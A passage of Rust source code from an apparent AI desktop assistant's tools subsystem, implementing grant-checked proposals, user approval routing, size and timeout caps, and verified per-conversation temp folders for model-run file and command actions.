//! Tools subsystem (T8 / spec S7): model-proposes, user-approves, Rust-core-executes.
//!
//! Data flow (the security boundary lives HERE, not in the renderer):
//! 1. `tools_propose` validates and normalizes an action against the user's
//!    folder grants. Nothing is executed. A proposal (exact stored action,
//!    canonical paths) lives in the Rust core for TTL 5 minutes,
//!    single-use.
//! 2. The core decides HOW the proposal is approved ([`approval_route`],
//!    S13/S14): `auto` when every grant it touches is in `allow` mode,
//!    `inline` (an approval card in the chat stream, answered through
//!    `tools_approval_respond`) for `ask` mode, `native` (a dialog the
//!    renderer cannot fake) whenever a computer-wide grant is involved. The
//!    renderer only ever ANSWERS a pending request the core created
//!    ([`ApprovalBroker`]); it can never originate an approval.
//! 3. `execute` runs ONLY the exact stored action — paths are
//!    re-canonicalized and re-verified under the grant right before use,
//!    so symlink swaps or grant revocations between propose and execute
//!    fail closed. A declined approval discards the proposal.
//!
//! Caps (spec S7): read/write ≤ 2 MiB, list depth ≤ 3 / 500 entries,
//! command output ≤ 64 KiB, command timeout 120 s, binary files refused.
//! `run_command` is ON by default since round 2 (S15), switchable with
//! `tools_set_run_command_enabled`; it asks in `ask` mode and runs without
//! a prompt only when its cwd sits in an `allow`-mode grant. The
//! conversation's session temp folder is not a stored grant: it follows the
//! strictest mode of the conversation's selected folders ([`scratch_mode`]),
//! so it runs without a prompt only when every selected folder allows.
//!
//! Destructive tools (S15): `move_path` (both ends inside granted scope,
//! symlink leaves refused, symlink components refused on the destination,
//! overwriting needs `overwrite: true`) and `delete_path` (to the OS trash
//! when one is reachable on the same volume, otherwise PERMANENT, which the
//! summary and approval text state explicitly). Grant roots, `$HOME`, the
//! app data dir and the sensitive deny-list can never be removed or moved
//! away, under any mode ([`grants::is_protected_removal_target`]).
//!
//! Audit: every propose/approve/deny/execute outcome is appended to
//! `tools-audit.log` (paths + summaries only — never file contents).

pub mod approvals;
pub mod audit;
pub mod diff;
pub mod grants;
pub mod save_skill;
pub mod share_artifact;
pub mod trash;
pub mod website;

use std::collections::HashMap;
use std::future::Future;
use std::path::{Path, PathBuf};
use std::sync::Mutex;
use std::time::{Duration, Instant, SystemTime};

use serde::{Deserialize, Serialize};
use tauri::{AppHandle, Emitter, Manager};

use crate::profile;
pub use approvals::{ApprovalBroker, ApprovalRequest, ShareAsk};
use audit::AuditEntry;
use grants::{ApprovalMode, GrantScope, GrantsStore};

// ---------------------------------------------------------------- caps --

/// Maximum bytes for one file read or write.
pub const MAX_FILE_BYTES: usize = 2 * 1024 * 1024;
/// Bytes sniffed for a NUL byte to detect binary files.
pub const BINARY_SNIFF_BYTES: usize = 8 * 1024;
/// Maximum entries returned by `list_files`.
pub const MAX_LIST_ENTRIES: usize = 500;

/// Directory-scan bound above the entry cap: read_dir stops reading here so
/// a huge flat folder can never be fully buffered (memory/time exhaustion
/// guard; the 500-entry output cap applies on top of this).
pub const MAX_LIST_SCAN: usize = MAX_LIST_ENTRIES + 256;
/// Maximum directory depth for `list_files` (relative to the root).
pub const MAX_LIST_DEPTH: usize = 3;
/// Maximum captured bytes per stream for `run_command`.
pub const MAX_OUTPUT_BYTES: usize = 64 * 1024;
/// Hard timeout for `run_command` (process is killed after this).
///
/// 120 s (was 30 s): real tasks download dependencies, build projects or
/// convert documents; at 30 s those were killed and the model wasted rounds
/// retrying them in smaller pieces.
pub const COMMAND_TIMEOUT: Duration = Duration::from_secs(120);

/// Bounded wait for the pipe-drain reader threads after the process (group)
/// is gone. A grandchild that outlives the shell can hold the pipes open;
/// waiting forever on it would make `execute` never return (B3). After this
/// grace the reader thread is abandoned: the output collected so far is
/// returned, marked truncated. Residual: the abandoned thread keeps draining
/// until every writer closes the pipe (or dies of SIGPIPE when it exits).
pub const DRAIN_GRACE: Duration = Duration::from_secs(2);
/// How long a pending proposal stays valid.
pub const PROPOSAL_TTL: Duration = Duration::from_secs(300);

// --------------------------------------------------------------- types --

/// One tool action, exactly as the model proposed it (serde-tagged JSON).
/// Paths are ABSOLUTE; they are canonicalized and grant-checked before a
/// proposal is stored, and re-verified at execute time.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub enum ToolAction {
    ReadFile {
        path: String,
    },
    ListFiles {
        path: String,
    },
    WriteFile {
        path: String,
        content: String,
    },
    ReplaceFile {
        path: String,
        old: String,
        new: String,
    },
    RunCommand {
        cmd: String,
        cwd_in_grant: String,
    },
    /// Move or rename a file/folder. Both ends must sit in granted scope.
    /// An existing destination is only replaced with `overwrite: true`
    /// (files only, never folders).
    MovePath {
        from: String,
        to: String,
        #[serde(default)]
        overwrite: bool,
    },
    /// Delete a file or folder: into the OS trash when reachable, otherwise
    /// permanently (stated in the summary and the approval text).
    DeletePath {
        path: String,
    },
    /// Copy an image the chat core generated (`source`, always directly
    /// under `app_data/images`) to `path` in granted scope: the
    /// `generate_image` tool's `save_path` (round 6). Same write rules as
    /// write_file (grant scope, deny-list, symlink walk, the grant's mode).
    /// NEVER deserialized: only the core builds it, from a file it just
    /// generated, so the renderer cannot name an arbitrary `source`.
    #[serde(skip_deserializing)]
    SaveImage {
        source: String,
        path: String,
    },
    /// R20-D: a self-contained website the model built (`write_website`),
    /// written to `path` in the conversation's session temp folder. Same
    /// write rules as write_file, the website cap (8 MiB) instead of 2 MiB,
    /// and the document is re-validated ([`website::validate_html`]).
    /// NEVER deserialized: only the core builds it, with a path it chose.
    #[serde(skip_deserializing)]
    WriteWebsite {
        path: String,
        content: String,
    },
}

impl ToolAction {
    pub fn kind(&self) -> &'static str {
        match self {
            ToolAction::ReadFile { .. } => "read_file",
            ToolAction::ListFiles { .. } => "list_files",
            ToolAction::WriteFile { .. } => "write_file",
            ToolAction::ReplaceFile { .. } => "replace_file",
            ToolAction::RunCommand { .. } => "run_command",
            ToolAction::MovePath { .. } => "move_path",
            ToolAction::DeletePath { .. } => "delete_path",
            ToolAction::SaveImage { .. } => "save_image",
            ToolAction::WriteWebsite { .. } => "write_website",
        }
    }
}

/// Structured rejection returned to the renderer as the IPC error value.
/// `kind` is stable (UI + tests match on it).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct Rejection {
    pub kind: String,
    pub message: String,
}

impl Rejection {
    pub fn new(kind: &str, message: impl Into<String>) -> Self {
        Rejection {
            kind: kind.to_string(),
            message: message.into(),
        }
    }
}

fn io_rejection(what: &str, err: std::io::Error) -> Rejection {
    Rejection::new("io", format!("{what}: {err}"))
}

/// A validated, normalized action ready to be stored as a proposal.
#[derive(Debug, Clone)]
pub struct Validated {
    /// Normalized action: paths replaced by their canonical forms.
    pub action: ToolAction,
    /// One-line summary (paths + counts, never contents).
    pub summary: String,
    /// Unified diff for write/replace proposals.
    pub diff: Option<String>,
    pub grant_id: Option<String>,
    pub canonical_path: Option<PathBuf>,
    /// move_path only: the destination's grant and canonical path.
    pub dest_grant_id: Option<String>,
    pub dest_path: Option<PathBuf>,
    /// delete_path only: no trash is reachable, the delete is permanent.
    pub permanent_delete: bool,
}

impl Validated {
    /// A single-path validation (every action except move_path).
    fn single(
        action: ToolAction,
        summary: String,
        diff: Option<String>,
        grant_id: String,
        canonical: PathBuf,
    ) -> Self {
        Validated {
            action,
            summary,
            diff,
            grant_id: Some(grant_id),
            canonical_path: Some(canonical),
            dest_grant_id: None,
            dest_path: None,
            permanent_delete: false,
        }
    }
}

/// A pending proposal held in the Rust core. The renderer only ever sees
/// the approval request built from it; the stored action cannot be
/// modified from outside.
#[derive(Debug, Clone)]
pub struct PendingProposal {
    pub id: String,
    pub profile_id: String,
    pub conversation_id: Option<i64>,
    pub action: ToolAction,
    pub summary: String,
    pub diff: Option<String>,
    pub grant_id: Option<String>,
    pub canonical_path: Option<PathBuf>,
    pub dest_grant_id: Option<String>,
    pub dest_path: Option<PathBuf>,
    pub permanent_delete: bool,
    pub created_at: Instant,
}

/// Rust-core state: pending proposals keyed by id, plus the inline
/// approval requests waiting for the user's answer (S14).
pub struct ToolsState {
    inner: Mutex<HashMap<String, PendingProposal>>,
    /// TTL for proposals. Tests shrink this to assert expiry.
    pub ttl: Duration,
    /// Inline approval requests the renderer may answer (and nothing else).
    pub approvals: ApprovalBroker,
    /// Per-conversation folder selection (grant ids), set with every chat
    /// send. A conversation without an entry sees every grant (legacy).
    scopes: Mutex<HashMap<i64, Vec<String>>>,
    /// Random id naming the session temp folders. Per run, and rotated on
    /// every realm switch (privacy fix: conversation ids are per realm, so
    /// the next user's conversation 1 must never reuse the previous user's
    /// `conversation-1` temp folder).
    session_id: Mutex<String>,
    /// Parent of the session temp folders (the OS temp dir in production;
    /// tests point it at a tempdir).
    pub scratch_base: PathBuf,
    /// R20-D sandboxed website preview: the gating marker. Canonical path
    /// of every file `write_website` wrote this session -> SHA-256 of the
    /// exact validated bytes. Only a file whose path AND current bytes
    /// match qualifies for the sandboxed site preview; anything else (a
    /// user's own .html, a website-*.html another tool overwrote) keeps the
    /// whitelist renderer. Cleared on every realm switch.
    websites: Mutex<HashMap<PathBuf, [u8; 32]>>,
    /// In-app browser protection: conversations whose current task fed
    /// browser results to the model (cleared by the user's next message).
    browsed: Mutex<std::collections::HashSet<i64>>,
    /// "Allow the browser for this session": same effect as the stored
    /// `browser_mode = allow`, in memory only (never persisted), until the
    /// app quits or the realm switches.
    browser_session_allow: std::sync::atomic::AtomicBool,
}

impl Default for ToolsState {
    fn default() -> Self {
        ToolsState {
            inner: Mutex::new(HashMap::new()),
            ttl: PROPOSAL_TTL,
            approvals: ApprovalBroker::default(),
            scopes: Mutex::new(HashMap::new()),
            session_id: Mutex::new(uuid::Uuid::new_v4().to_string()),
            scratch_base: std::env::temp_dir(),
            websites: Mutex::new(HashMap::new()),
            browsed: Mutex::new(std::collections::HashSet::new()),
            browser_session_allow: std::sync::atomic::AtomicBool::new(false),
        }
    }
}

/// Id prefix of the synthetic session temp-folder grants (never stored in
/// `tools.json`; they exist only for the running app).
pub const SCRATCH_GRANT_PREFIX: &str = "session-tmp-";

impl ToolsState {
    /// Scope one conversation to the selected grant ids (`None` clears the
    /// scope: every grant of the profile applies, the pre-selection
    /// behavior).
    pub fn set_conversation_scope(&self, conversation_id: i64, grant_ids: Option<Vec<String>>) {
        let Ok(mut scopes) = self.scopes.lock() else {
            return;
        };
        match grant_ids {
            Some(ids) => {
                scopes.insert(conversation_id, ids);
            }
            None => {
                scopes.remove(&conversation_id);
            }
        }
    }

    /// The conversation's selected grant ids, when it has a scope.
    pub fn conversation_scope(&self, conversation_id: Option<i64>) -> Option<Vec<String>> {
        let conversation_id = conversation_id?;
        self.scopes.lock().ok()?.get(&conversation_id).cloned()
    }

    /// This run's temp folder for one conversation (not created here).
    pub fn scratch_dir(&self, conversation_id: i64) -> PathBuf {
        let session = self
            .session_id
            .lock()
            .map(|id| id.clone())
            .unwrap_or_else(|p| p.into_inner().clone());
        self.scratch_base
            .join("helmcode-desktop")
            .join(session)
            .join(format!("conversation-{conversation_id}"))
    }

    /// A realm switch (login or sign-out, privacy fix): forget every
    /// per-conversation scope and pending proposal of the previous user and
    /// start a new session temp namespace, so nothing keyed by a
    /// conversation id carries over to the next user's realm.
    pub fn reset_for_realm_switch(&self) {
        if let Ok(mut scopes) = self.scopes.lock() {
            scopes.clear();
        }
        if let Ok(mut pending) = self.inner.lock() {
            pending.clear();
        }
        if let Ok(mut id) = self.session_id.lock() {
            *id = uuid::Uuid::new_v4().to_string();
        }
        if let Ok(mut websites) = self.websites.lock() {
            websites.clear();
        }
        if let Ok(mut browsed) = self.browsed.lock() {
            browsed.clear();
        }
        // The next user decides for themselves.
        self.set_browser_session_allow(false);
    }

    /// Is the in-app browser allowed without asking for this session?
    pub fn browser_session_allowed(&self) -> bool {
        self.browser_session_allow
            .load(std::sync::atomic::Ordering::SeqCst)
    }

    pub fn set_browser_session_allow(&self, allowed: bool) {
        self.browser_session_allow
            .store(allowed, std::sync::atomic::Ordering::SeqCst);
    }

    /// A browser result was fed to the model in this conversation.
    pub fn mark_browsed(&self, conversation_id: i64) {
        if let Ok(mut browsed) = self.browsed.lock() {
            browsed.insert(conversation_id);
        }
    }

    /// The user sent a new message: the browsing guard of that
    /// conversation ends.
    pub fn clear_browsed(&self, conversation_id: i64) {
        if let Ok(mut browsed) = self.browsed.lock() {
            browsed.remove(&conversation_id);
        }
    }

    /// Did the current task of this conversation browse the web? A
    /// poisoned lock reads as "yes" (fail closed).
    pub fn browsed(&self, conversation_id: Option<i64>) -> bool {
        let Some(id) = conversation_id else {
            return false;
        };
        self.browsed
            .lock()
            .map(|set| set.contains(&id))
            .unwrap_or(true)
    }

    /// Record that `write_website` wrote these validated `bytes` at the
    /// canonical `path` (the gating marker of the sandboxed site preview).
    pub fn record_website(&self, path: &Path, bytes: &[u8]) {
        if let Ok(mut websites) = self.websites.lock() {
            websites.insert(path.to_path_buf(), sha256(bytes));
        }
    }

    /// Whether the file at the canonical `path`, holding `bytes` now,
    /// is a website `write_website` wrote this session: named
    /// `website-*.html`, inside this session's temp folders, recorded by
    /// the tool, and byte-for-byte what it validated and wrote.
    pub fn is_tool_website(&self, path: &Path, bytes: &[u8]) -> bool {
        let named = path
            .file_name()
            .and_then(|name| name.to_str())
            .is_some_and(|name| name.starts_with("website-") && name.ends_with(".html"));
        let in_session = self
            .scratch_dir(0)
            .parent()
            .and_then(|root| std::fs::canonicalize(root).ok())
            .is_some_and(|root| grants::is_under(&root, path));
        if !named || !in_session {
            return false;
        }
        self.websites
            .lock()
            .ok()
            .and_then(|websites| websites.get(path).copied())
            .is_some_and(|recorded| recorded == sha256(bytes))
    }
}

fn sha256(bytes: &[u8]) -> [u8; 32] {
    use sha2::Digest as _;
    sha2::Sha256::digest(bytes).into()
}

/// The synthetic grant over a conversation's session temp folder, folder
/// scope. It is not in `tools.json`. Its `ask` mode is only the default
/// (validation, execution and the share reader never read it):
/// [`approve_proposal`] overrides it with [`scratch_mode`], derived from
/// the conversation's selected folders, before routing.
fn scratch_grant(profile_id: &str, conversation_id: i64, canonical: PathBuf) -> grants::Grant {
    grants::Grant {
        id: format!("{SCRATCH_GRANT_PREFIX}{conversation_id}"),
        canonical_path: canonical,
        granted_at: audit::timestamp_now_rfc3339(),
        profile_id: profile_id.to_string(),
        scope: GrantScope::Folder,
        mode: ApprovalMode::Ask,
    }
}

/// The approval mode `run_command` in a conversation's session temp folder
/// inherits (R24; file actions there never prompt, see [`scratch_grant_mode`]):
/// the STRICTEST mode among the conversation's selected folder grants and
/// the profile's computer-wide grant (when there is one, since it is never
/// scoped away). It is `allow` only when the conversation has a scope, at
/// least one selected folder grant still exists, and every one of those
/// grants allows.
///
/// Conservative interpretation, documented: no scope (legacy, every grant
/// applies), an EMPTY selection (the temp folder is then the only
/// workspace, and the user picked no folder whose mode it could follow) or
/// selected ids that no longer exist all keep `ask`. Folder grants in `ask`
/// that cover the temp folder path itself still win through
/// [`GrantsStore::governing_mode`] at routing time. Pure.
pub fn scratch_mode(
    store: &GrantsStore,
    profile_id: &str,
    scope: Option<&[String]>,
) -> ApprovalMode {
    let Some(selected) = scope else {
        return ApprovalMode::Ask;
    };
    let grants = store.grants_for(profile_id);
    let folders: Vec<&grants::Grant> = grants
        .iter()
        .copied()
        .filter(|grant| grant.scope == GrantScope::Folder && selected.contains(&grant.id))
        .collect();
    if folders.is_empty() {
        return ApprovalMode::Ask;
    }
    let all_allow = folders
        .iter()
        .copied()
        .chain(
            grants
                .iter()
                .copied()
                .filter(|grant| grant.scope == GrantScope::ComputerWide),
        )
        .all(|grant| grant.mode == ApprovalMode::Allow);
    if all_allow {
        ApprovalMode::Allow
    } else {
        ApprovalMode::Ask
    }
}

/// The mode the session temp folder grant gets for one proposal (R25).
/// File actions there never prompt: the folder is the app's own per
/// conversation scratch space, so writing or deleting inside it cannot
/// touch the user's files. `run_command` keeps `inherited` (the
/// [`scratch_mode`] of the selection), because a command started there can
/// reach anything on the computer. A user folder grant in `ask` that covers
/// the temp path, and the post-browsing guard, still apply on top. Pure.
pub fn scratch_grant_mode(action: &ToolAction, inherited: ApprovalMode) -> ApprovalMode {
    match action {
        ToolAction::RunCommand { .. } => inherited,
        _ => ApprovalMode::Allow,
    }
}

/// Create (owner-only on unix) and canonicalize a session temp folder.
fn ensure_scratch_dir(state: &ToolsState, conversation_id: i64) -> Result<PathBuf, Rejection> {
    verified_scratch_dir(
        &state.scratch_base,
        &state.scratch_dir(conversation_id),
        true,
    )
}

/// The session temp folder `leaf` (under `base`, the system temp dir),
/// verified level by level before it is trusted as a workspace whose file
/// actions never prompt (R25). The system temp dir can be shared with
/// other local users, so every level below `base` must be a real
/// directory (never a symlink); on unix it must also be owned by this user
/// and closed to others (a level this user owns with looser bits, e.g.
/// created by an older version with the umask, is tightened to 0700).
/// Finally the canonical path must be exactly `canonical(base)/<levels>`,
/// so nothing can redirect the folder elsewhere. `create` makes missing
/// levels (mode 0700 on unix).
fn verified_scratch_dir(base: &Path, leaf: &Path, create: bool) -> Result<PathBuf, Rejection> {
    let unsafe_folder = || Rejection::new("scope", "the session temp folder is not safe to use");
    let rel = leaf.strip_prefix(base).map_err(|_| unsafe_folder())?;
    let mut current = base.to_path_buf();
    for part in rel.components() {
        let std::path::Component::Normal(name) = part else {
            return Err(unsafe_folder());
        };
        current.push(name);
        match std::fs::symlink_metadata(&current) {
            Err(err) if err.kind() == std::io::ErrorKind::NotFound && create => {
                #[cfg(unix)]
                let builder = {
                    use std::os::unix::fs::DirBuilderExt;
                    let mut builder = std::fs::DirBuilder::new();
                    builder.mode(0o700);
                    builder
                };
                #[cfg(not(unix))]
                let builder = std::fs::DirBuilder::new();
                match builder.create(&current) {
                    Ok(()) => {}
                    Err(err) if err.kind() == std::io::ErrorKind::AlreadyExists => {}
                    Err(err) => {
                        return Err(io_rejection("cannot create the session temp folder", err));
                    }
                }
            }
            Err(err) => return Err(io_rejection("cannot open the session temp folder", err)),
            Ok(_) => {}
        }
        let meta = std::fs::symlink_metadata(&current)
            .map_err(|err| io_rejection("cannot open the session temp folder", err))?;
        if meta.file_type().is_symlink() || !meta.is_dir() {
            return Err(unsafe_folder());
        }
        #[cfg(unix)]
        {
            use std::os::unix::fs::{MetadataExt, PermissionsExt};
            // SAFETY: getuid has no preconditions and cannot fail.
            if meta.uid() != unsafe { libc::getuid() } {
                return Err(unsafe_folder());
            }
            if meta.mode() & 0o077 != 0 {
                std::fs::set_permissions(&current, std::fs::Permissions::from_mode(0o700))
                    .map_err(|err| io_rejection("cannot protect the session temp folder", err))?;
            }
        }
    }
    let canonical = std::fs::canonicalize(leaf)
        .map_err(|err| io_rejection("cannot resolve the session temp folder", err))?;
    let expected = std::fs::canonicalize(base)
        .map_err(|err| io_rejection("cannot resolve the temp folder", err))?
        .join(rel);
    if canonical != expected {
        return Err(unsafe_folder());
    }
    Ok(canonical)
}

/// The grants one conversation may use (S-folder-picker):
/// - no conversation, or no scope set → the whole store (legacy);
/// - otherwise only the selected folder grants plus the computer-wide grant
///   ([`GrantsStore::scoped_to`]);
/// - NOTHING selected and no computer-wide grant → the session temp folder
///   is the only workspace (created on demand), so writes can still land
///   somewhere the user approves, never in their folders.
pub fn effective_store(
    store: &GrantsStore,
    state: &ToolsState,
    profile_id: &str,
    conversation_id: Option<i64>,
) -> Result<GrantsStore, Rejection> {
    let (Some(conversation_id), Some(selected)) =
        (conversation_id, state.conversation_scope(conversation_id))
    else {
        return Ok(store.clone());
    };
    let mut scoped = store.scoped_to(profile_id, &selected);
    if scoped.grants_for(profile_id).is_empty() {
        let canonical = ensure_scratch_dir(state, conversation_id)?;
        scoped
            .grants
            .push(scratch_grant(profile_id, conversation_id, canonical));
    }
    Ok(scoped)
}

/// `only_scratch`: replace the store's grants with the conversation's
/// session temp-folder grant ALONE (created on demand), so a fallback
/// proposal can only ever land in that folder, whatever else is granted.
/// Otherwise the store is returned unchanged.
fn with_session_scratch(
    mut store: GrantsStore,
    state: &ToolsState,
    profile_id: &str,
    conversation_id: Option<i64>,
    only_scratch: bool,
) -> Result<GrantsStore, Rejection> {
    if !only_scratch {
        return Ok(store);
    }
    let conversation_id = conversation_id
        .ok_or_else(|| Rejection::new("protocol", "a session temp folder needs a conversation"))?;
    let canonical = ensure_scratch_dir(state, conversation_id)?;
    store.grants = vec![scratch_grant(profile_id, conversation_id, canonical)];
    Ok(store)
}

/// The session temp-folder grant behind a stored proposal, when it targets
/// one (resolved from the running state, never from `tools.json`).
fn session_grants(state: &ToolsState, proposal: &PendingProposal) -> Vec<grants::Grant> {
    let Some(conversation_id) = proposal.conversation_id else {
        return Vec::new();
    };
    let id = format!("{SCRATCH_GRANT_PREFIX}{conversation_id}");
    let touches = proposal.grant_id.as_deref() == Some(id.as_str())
        || proposal.dest_grant_id.as_deref() == Some(id.as_str());
    if !touches {
        return Vec::new();
    }
    match verified_scratch_dir(
        &state.scratch_base,
        &state.scratch_dir(conversation_id),
        false,
    ) {
        Ok(canonical) => vec![scratch_grant(
            &proposal.profile_id,
            conversation_id,
            canonical,
        )],
        Err(_) => Vec::new(),
    }
}

/// Result of an executed proposal. Only the approved action's OWN output
/// is returned (read content, list entries, command output).
#[derive(Debug, Clone, Serialize, Default)]
pub struct ToolOutcome {
    pub action: String,
    pub summary: String,
    pub content: Option<String>,
    pub entries: Option<Vec<String>>,
    pub bytes_written: Option<u64>,
    pub stdout: Option<String>,
    pub stderr: Option<String>,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    /// Absolute paths of the regular files this action created or changed
    /// (inside the grant). The chat shows them as preview chips and the
    /// model is told where its work landed.
    pub produced: Vec<String>,
}

/// `tools_settings_get` view.
#[derive(Debug, Clone, Serialize)]
pub struct ToolsSettingsView {
    pub tools_allow_run_command: bool,
    /// Stored in-app browser permission mode (`ask` by default).
    pub browser_mode: ApprovalMode,
    /// The browser is allowed without asking until the app quits (set from
    /// the chat suggestion; not persisted).
    pub browser_session_allow: bool,
    /// Which browser the assistant drives (`in_app` by default).
    pub browser_backend: grants::BrowserBackendKind,
}

// -------------------------------------------------------- output roles --
//
// Round 17: the tool that PRODUCES a file declares what it is for the turn,
// so the preview pane opens the file the user asked for instead of guessing
// from names. A command that renders a document (html -> PDF, a docx/xlsx
// generator) declares that document the DELIVERABLE; everything else a
// command leaves behind (page and cover rasterisations, downloaded fonts,
// screenshots, helper output) is a BYPRODUCT. A moved/renamed document stays
// the deliverable. Generated images are declared by the chat core (the
// generate_image tool). Files the model writes itself (write_file,
// replace_file) are NOT declared: they are byproducts unless the final
// message names them, which the renderer already checks.

/// What a produced file is for the turn.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum OutputRole {
    Deliverable,
    Byproduct,
}

/// The kind of a declared deliverable.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum DeliverableKind {
    Document,
    Image,
}

/// One produced file with its declared role (`kind` only for deliverables).
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DeclaredOutput {
    pub path: String,
    pub role: OutputRole,
    pub kind: Option<DeliverableKind>,
}

impl DeclaredOutput {
    pub fn deliverable(path: impl Into<String>, kind: DeliverableKind) -> Self {
        Self {
            path: path.into(),
            role: OutputRole::Deliverable,
            kind: Some(kind),
        }
    }

    pub fn byproduct(path: impl Into<String>) -> Self {
        Self {
            path: path.into(),
            role: OutputRole::Byproduct,
            kind: None,
        }
    }
}

/// Final-document formats: what a render/convert step exists to produce.
const DOCUMENT_EXTENSIONS: &[&str] = &[
    "pdf", "docx", "doc", "odt", "rtf", "pptx", "ppt", "odp", "key", "xlsx", "xls", "ods", "epub",
    "pages", "numbers",
];

/// Whether `path` is a final-document format (case-insensitive extension).
pub fn is_document_path(path: &str) -> bool {
    Path::new(path)
        .extension()
        .and_then(|ext| ext.to_str())
        .is_some_and(|ext| {
            DOCUMENT_EXTENSIONS
                .iter()
                .any(|known| known.eq_ignore_ascii_case(ext))
        })
}

/// The roles the tool `action_kind` (`ToolAction::kind`) declares for the
/// files it produced. See the section comment for the contract.
pub fn declare_outputs(action_kind: &str, produced: &[String]) -> Vec<DeclaredOutput> {
    match action_kind {
        "run_command" => produced
            .iter()
            .map(|path| {
                if is_document_path(path) {
                    DeclaredOutput::deliverable(path.clone(), DeliverableKind::Document)
                } else {
                    DeclaredOutput::byproduct(path.clone())
                }
            })
            .collect(),
        "move_path" => produced
            .iter()
            .filter(|path| is_document_path(path))
            .map(|path| DeclaredOutput::deliverable(path.clone(), DeliverableKind::Document))
            .collect(),
        // R20-D: the website the user asked for IS the turn's deliverable.
        "write_website" => produced
            .iter()
            .map(|path| DeclaredOutput::deliverable(path.clone(), DeliverableKind::Document))
            .collect(),
        _ => Vec::new(),
    }
}

// --------------------------------------------------------------- utils --

/// The tools store folder: the signed-in user's realm (privacy fix: folder
/// grants, approval modes, the run_command switch and the audit log are per
/// user). Every guard that must see the WHOLE app data folder (the sandbox
/// protection, the generated images) derives the root from it with
/// `realm::root_of`, so a realm never narrows what is protected.
fn data_dir(app: &AppHandle) -> Result<PathBuf, String> {
    crate::realm::active_dir(app)
}

fn load_store(dir: &Path) -> Result<GrantsStore, Rejection> {
    grants::load_or_seed(dir).map_err(|err| Rejection::new("io", err))
}

fn audit_event(dir: &Path, entry: AuditEntry) -> Result<(), Rejection> {
    audit::append(dir, &entry)
        .map_err(|err| Rejection::new("io", format!("cannot write audit log: {err}")))
}

fn prune_expired(map: &mut HashMap<String, PendingProposal>, ttl: Duration) {
    map.retain(|_, proposal| proposal.created_at.elapsed() <= ttl);
}

// -------------------------------------------------------------- propose --

/// Parse the renderer-supplied action JSON into a `ToolAction`.
/// Unknown kinds and malformed JSON are rejected with kind `unknown_action`.
pub fn parse_action(action_json: &str) -> Result<ToolAction, Rejection> {
    serde_json::from_str(action_json)
        .map_err(|err| Rejection::new("unknown_action", format!("unrecognized tool action: {err}")))
}

/// Diff helper for write proposals: returns (diff, note) comparing the
/// proposed content with the current file when it is readable text.
fn diff_against_current(
    canonical: &Path,
    content: &str,
) -> Result<(Option<String>, String), Rejection> {
    let meta = match std::fs::metadata(canonical) {
        Ok(meta) => meta,
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
            // New file: the diff is a pure addition.
            let diff_text = diff::unified_diff(&canonical.display().to_string(), "", content);
            return Ok((Some(diff_text), String::new()));
        }
        Err(err) => return Err(io_rejection("cannot stat write target", err)),
    };
    if !meta.is_file() {
        return Err(Rejection::new(
            "protocol",
            "write target exists and is not a regular file",
        ));
    }
    if meta.len() as usize > MAX_FILE_BYTES {
        // Overwriting is still legitimate; there is just no old content to
        // diff against within the cap.
        return Ok((None, " (existing file over cap, no diff)".to_string()));
    }
    let bytes =
        std::fs::read(canonical).map_err(|err| io_rejection("cannot read write target", err))?;
    if is_binary(&bytes) {
        return Ok((None, " (overwrite binary file, no diff)".to_string()));
    }
    match String::from_utf8(bytes) {
        Ok(old) => {
            let diff_text = diff::unified_diff(&canonical.display().to_string(), &old, content);
            Ok((Some(diff_text), String::new()))
        }
        Err(_) => Ok((None, " (overwrite non-UTF-8 file, no diff)".to_string())),
    }
}

/// Validate and normalize an action against the grants store. This NEVER
/// executes anything: read_file/list_files only resolve paths, write/replace
/// read the CURRENT file solely to render the proposal diff, run_command
/// only checks the flag and cwd grant.
pub fn validate_action(
    store: &GrantsStore,
    profile_id: &str,
    action: &ToolAction,
) -> Result<Validated, Rejection> {
    match action {
        ToolAction::ReadFile { path } => {
            let (grant_id, canonical) = grants::resolve_under_grant(store, profile_id, path)?;
            Ok(Validated::single(
                ToolAction::ReadFile {
                    path: canonical.display().to_string(),
                },
                format!("read_file {}", canonical.display()),
                None,
                grant_id,
                canonical,
            ))
        }
        ToolAction::ListFiles { path } => {
            let (grant_id, canonical) = grants::resolve_under_grant(store, profile_id, path)?;
            Ok(Validated::single(
                ToolAction::ListFiles {
                    path: canonical.display().to_string(),
                },
                format!("list_files {}", canonical.display()),
                None,
                grant_id,
                canonical,
            ))
        }
        ToolAction::WriteFile { path, content } => {
            if content.len() > MAX_FILE_BYTES {
                return Err(Rejection::new(
                    "too_large",
                    format!(
                        "content is {} bytes; cap is {MAX_FILE_BYTES}",
                        content.len()
                    ),
                ));
            }
            let (grant_id, canonical) = grants::resolve_under_grant(store, profile_id, path)?;
            let (diff_text, note) = diff_against_current(&canonical, content)?;
            let (added, removed) = diff_text
                .as_deref()
                .map(diff::diff_line_counts)
                .unwrap_or((0, 0));
            let summary = format!(
                "write_file {} (+{added} −{removed} lines, {} bytes){note}",
                canonical.display(),
                content.len()
            );
            Ok(Validated::single(
                ToolAction::WriteFile {
                    path: canonical.display().to_string(),
                    content: content.clone(),
                },
                summary,
                diff_text,
                grant_id,
                canonical,
            ))
        }
        ToolAction::ReplaceFile { path, old, new } => {
            if old.is_empty() {
                return Err(Rejection::new("protocol", "old text must not be empty"));
            }
            let (grant_id, canonical) = grants::resolve_under_grant(store, profile_id, path)?;
            // Read the current file only to validate uniqueness and render
            // the proposal diff. Uniqueness is re-checked at execute time.
            let current = read_capped_text(&canonical)?;
            let matches = current.matches(old.as_str()).count();
            if matches == 0 {
                return Err(Rejection::new("not_found", "old text not found in file"));
            }
            if matches > 1 {
                return Err(Rejection::new(
                    "ambiguous",
                    format!("old text matches {matches} times, not unique"),
                ));
            }
            let updated_len = current.len() - old.len() + new.len();
            if updated_len > MAX_FILE_BYTES {
                return Err(Rejection::new(
                    "too_large",
                    "resulting file would exceed the 2 MiB cap",
                ));
            }
            let updated = current.replacen(old.as_str(), new.as_str(), 1);
            let diff_text =
                diff::unified_diff(&canonical.display().to_string(), &current, &updated);
            let (added, removed) = diff::diff_line_counts(&diff_text);
            let summary = format!(
